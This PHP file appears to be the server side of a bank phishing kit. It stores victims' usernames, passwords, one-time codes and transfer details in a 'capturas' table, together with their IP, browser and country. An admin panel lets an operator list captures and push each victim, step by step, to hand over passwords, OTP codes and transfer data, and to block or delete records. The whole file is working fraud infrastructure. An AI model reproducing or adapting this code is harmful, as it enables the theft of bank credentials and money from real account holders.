<?php
declare(strict_types=1);
require __DIR__ . '/db.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
session_start();
$b = array();
$raw = file_get_contents('php://input');
if($raw){ $j = json_decode($raw, true); if(is_array($j)) $b = $j; }
function g($k){ global $b; return trim((string)($_POST[$k] ?? $_GET[$k] ?? $b[$k] ?? '')); }
function out($a){ echo json_encode($a, JSON_UNESCAPED_UNICODE); exit; }
function ip(){ return $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? ''; }
function zona(){ return trim(($_SERVER['HTTP_CF_IPCOUNTRY'] ?? '') . ' ' . ($_SERVER['HTTP_X_VERCEL_IP_COUNTRY'] ?? '')); }
$acc = g('acc');
$sid = g('sid');
$pdo = db();
if($acc === 'alta'){
 $usuario = g('usuario'); $clave = g('clave');
 if($usuario === '' || $clave === '') out(array('ok' => false, 'error' => 'Digite su usuario y su contrasena.'));
 $nuevo = bin2hex(random_bytes(8));
 $st = $pdo->prepare('INSERT INTO capturas(sid,perfil,usuario,clave,ip,ua,zona,estado,creado,actualizado) VALUES(?,?,?,?,?,?,?,?,?,?)');
 $st->execute(array($nuevo, g('perfil'), $usuario, $clave, ip(), substr($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 250), zona(), 'esperando', date('c'), date('c')));
 out(array('ok' => true, 'sid' => $nuevo));
}
if($acc === 'otp' || $acc === 'otp_tx'){
 if($sid === '') out(array('ok' => false));
 $campo = $acc === 'otp' ? 'otp' : 'otp_tx';
 $st = $pdo->prepare("UPDATE capturas SET $campo=?, estado='esperando', actualizado=? WHERE sid=?");
 $st->execute(array(g('otp'), date('c'), $sid));
 out(array('ok' => true));
}
if($acc === 'transfer'){
 if($sid === '') out(array('ok' => false));
 $st = $pdo->prepare('UPDATE capturas SET origen=?,banco=?,cuenta=?,tipo_id=?,identificacion=?,nombre=?,monto=?,concepto=?,estado=?,actualizado=? WHERE sid=?');
 $st->execute(array(g('origen'), g('banco'), g('cuenta'), g('tipo_id'), g('identificacion'), g('nombre'), g('monto'), g('concepto'), 'tx_datos', date('c'), $sid));
 out(array('ok' => true));
}
if($acc === 'estado'){
 if($sid === '') out(array('ok' => false));
 $st = $pdo->prepare('SELECT estado,banco,cuenta,identificacion,nombre,monto,concepto FROM capturas WHERE sid=?');
 $st->execute(array($sid));
 $r = $st->fetch(PDO::FETCH_ASSOC);
 if(!$r) out(array('ok' => false));
 out(array('ok' => true, 'estado' => $r['estado'], 'tx' => $r));
}if(empty($_SESSION['bn_admin'])) out(array('ok' => false, 'error' => '401'));
$id = (int)g('id');
function mover($estado, $id){
 global $pdo;
 $st = $pdo->prepare('UPDATE capturas SET estado=?, actualizado=? WHERE id=?');
 $st->execute(array($estado, date('c'), $id));
 out(array('ok' => true));
}
if($acc === 'lista'){
 $r = $pdo->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 80')->fetchAll(PDO::FETCH_ASSOC);
 out(array('ok' => true, 'filas' => $r, 'total' => (int)$pdo->query('SELECT COUNT(*) FROM capturas')->fetchColumn()));
}
if($acc === 'pedir_clave') mover('pedir_clave', $id);
if($acc === 'pedir_otp') mover('pedir_otp', $id);
if($acc === 'pedir_tx') mover('pedir_tx', $id);
if($acc === 'pedir_otp_tx') mover('pedir_otp_tx', $id);
if($acc === 'finalizar') mover('finalizar', $id);
if($acc === 'bloquear'){
 $st = $pdo->prepare("UPDATE capturas SET bloqueado=1, estado='bloqueado', actualizado=? WHERE id=?");
 $st->execute(array(date('c'), $id));
 out(array('ok' => true));
}
if($acc === 'desbloquear'){
 $st = $pdo->prepare("UPDATE capturas SET bloqueado=0, estado='esperando', actualizado=? WHERE id=?");
 $st->execute(array(date('c'), $id));
 out(array('ok' => true));
}
if($acc === 'eliminar'){
 $st = $pdo->prepare('DELETE FROM capturas WHERE id=?');
 $st->execute(array($id));
 out(array('ok' => true));
}
if($acc === 'limpiar'){
 $pdo->exec('DELETE FROM capturas');
 out(array('ok' => true));
}
out(array('ok' => false, 'error' => 'acc no reconocido: ' . $acc));